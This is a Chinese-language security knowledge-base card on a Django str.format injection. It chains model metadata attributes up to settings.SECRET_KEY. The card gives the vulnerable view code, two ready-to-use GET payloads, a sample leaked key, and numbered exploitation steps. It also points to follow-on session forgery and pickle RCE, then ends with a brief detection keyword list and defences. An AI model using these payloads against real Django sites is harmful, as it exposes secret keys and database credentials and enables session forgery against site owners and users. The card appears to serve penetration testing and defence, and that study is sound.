---
id: web-python-ssti-django-str-format-model-meta-app-config-admin-settings-secret-key
title: Django str.format 注入经模型元数据链读 SECRET_KEY：user.groups.model._meta.app_config.module.admin.settings（admin 应用 models.py 顶部导入 settings）
type: scenario
domain: web
path: web/python/ssti
technique: django-format-injection-model-meta-app-config-module-admin-settings-secret-key
tags:
- python
- django
- format-string
- str-format
- injection
- secret-key
- information-disclosure
- web
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
verification:
  verified_by: verifier-V1534
  verified_at: '2026-12-22T14:45:03+08:00'
  notes: 已对照原文全文与截图 04/05 核对：admin models.py 顶部 import settings、两条 payload（user.groups.model 与 user.user_permissions.model 经 _meta.app_config.module.admin.settings.SECRET_KEY）与 AnonymousUser 回显均一致；与既有匿名用户 _groups 链、模板 SSTI source_field.opts 链的载荷与入口不同，边界成立。未实跑。
url: /docs/web/python/ssti/web-python-ssti-django-str-format-model-meta-app-config-admin-settings-secret-key/
draft: false
kb_aliases:
- '{user.groups.model._meta.app_config.module.admin.settings.SECRET_KEY}'
- _meta.app_config.module.admin.settings
- Django format 注入读 settings
- admin models.py settings
- user.user_permissions.model 属性链
---

## 一句话结论

Django 视图 `str.format` 注入且上下文只有 `user` 对象时，可用 `{user.groups.model._meta.app_config.module.admin.settings.SECRET_KEY}`（或 `{user.user_permissions.model._meta.app_config.module.admin.settings.SECRET_KEY}`）沿对象关系逐层属性遍历：`groups`/`user_permissions` 关系 → 模型类 → `_meta` → `app_config` → `module` → `admin`（Django 自带 admin 应用的 models 模块，其顶部 `from django.conf import settings`）→ `settings` → `SECRET_KEY`，无需登录即可读出项目密钥（原文称由此还可获取数据库账号密码、Web 加密密钥等配置）。

## 原理

- **注入点**：视图 `template = 'Hello {user}, This is your email: ' + request.GET.get('email'); return HttpResponse(template.format(user=request.user))`——用户输入拼在格式串尾部，`str.format` 会对其中的 `{...}` 求值，支持属性（`.`）与下标（`[]`）访问，且不像 Django 模板那样封锁下划线属性，所以 `_meta` 可直接用。
- **属性链（原文实测）**：
  - `user.groups`（或 `user.user_permissions`）：User 的反向多对多关系管理器（匿名用户 AnonymousUser 也带 `groups`/`user_permissions` 属性，指向 EmptyManager）；
  - `.model`：关系对应的模型类（Group / Permission）；
  - `._meta`：模型 Options（Django 元数据对象）；
  - `.app_config`：模型所属应用的 AppConfig；
  - `.module`：该应用的 models 模块；
  - `.admin`：进入 Django 自带 admin 应用的 models 模块（原文在 `site-packages/django/contrib/admin/models.py` 第 5 行看到 `from django.conf import settings`，即该模块全局持有 settings）；
  - `.settings`：模块级导入的 settings 对象；
  - `.SECRET_KEY`：项目密钥。
- **原文两个可用 payload**：
  - `{user.groups.model._meta.app_config.module.admin.settings.SECRET_KEY}`
  - `{user.user_permissions.model._meta.app_config.module.admin.settings.SECRET_KEY}`
- **为什么能成立**：Django 框架庞大、模型关系与元数据对象彼此可达，从 `request.user` 出发可以经关系/元数据一路走到导入了 settings 的模块；`str.format` 的属性遍历没有任何访问控制。原文还指出由此可取得数据库账号密码、Web 加密密钥等信息。
- **版本边界**：属性链依赖具体 Django 版本各模块的导入情况（原文环境实测成立，回显为 `Hello AnonymousUser, This is your email: <SECRET_KEY>`）；若某版本 `module.admin` 不可达，可换用 `__class__.__init__.__globals__[settings]`、`_groups.__class__.__base__.__init__.__globals__[QuerySet].__init__.__globals__[settings]` 等链（见关联卡）。

## 触发条件

- Django 视图把用户可控输入拼进 `.format(...)` 的格式串，且至少传入 `user`（`request.user`）。
- 目标 Django 版本中该属性链可达（`user.groups.model._meta.app_config.module.admin.settings` 或 `user.user_permissions.model...` 可解析）。
- 响应回显 format 结果。

## 利用步骤

1. 找到 format 注入点（`?email={...}` 回显）。
2. 逐段探测：`{user.groups.model}` → `{user.groups.model._meta}` → `{..._meta.app_config}` → `{...module}` → `{...admin}` → `{...settings}` → `.SECRET_KEY`。
3. 或直接用原文 payload：`?email={user.user_permissions.model._meta.app_config.module.admin.settings.SECRET_KEY}`（登录/匿名均可，原文回显 AnonymousUser）。
4. 拿到 SECRET_KEY 后可继续：伪造签名 cookie/session、密码重置 token 等（见关联卡）。

## PoC

```text
GET /?email={user.groups.model._meta.app_config.module.admin.settings.SECRET_KEY}
GET /?email={user.user_permissions.model._meta.app_config.module.admin.settings.SECRET_KEY}

# 原文回显
Hello AnonymousUser, This is your email: u*z4!r-p0p65*khv%!hcdued$a$8c1*^*^cg9#p_=l-zyb2f#y(
```

说明：以上为原文本地环境实测的请求与回显（示例密钥为作者本地配置），未在本机复现。

## 变体与关联

- 同注入：[[web-python-ssti-django-str-format-user-password-hash-leak]]（`{user.password}` 密码哈希泄露）、[[web-python-deserialization-django-format-injection-secret-key-pickle-session-rce]]（`__class__.__init__.__globals__[settings]` 链 → session RCE）、[[web-python-ssti-django-str-format-anonymoususer-groups-manager-queryset-settings-secret-key]]（`_groups`→Manager→QuerySet→settings 链）。
- 模板 SSTI 版本（`_meta` 被下划线限制时的公共属性替代链）：[[web-python-ssti-django-model-meta-settings-secret-key-leak]]（`source_field.opts.app_config.module.settings`）。
- 拿到 SECRET_KEY 后：[[web-python-framework-django-signed-cookies-session-forge-auth-user-hash]]。
- 变体：`user.groups.model` 与 `user.user_permissions.model` 两条路径；可继续经 `settings.DATABASES` 等读数据库账号密码。

## 检测与防御

- 检测：请求参数含 `_meta`、`app_config`、`module`、`settings`、`SECRET_KEY`、`__globals__` 等；响应中出现约 50 位的随机串（SECRET_KEY 形态）。
- 防御：不要对含用户输入的字符串调用 `.format`；对回显输入转义花括号；SECRET_KEY 泄露后立即轮换；升级 Django 并复核旧版属性链。
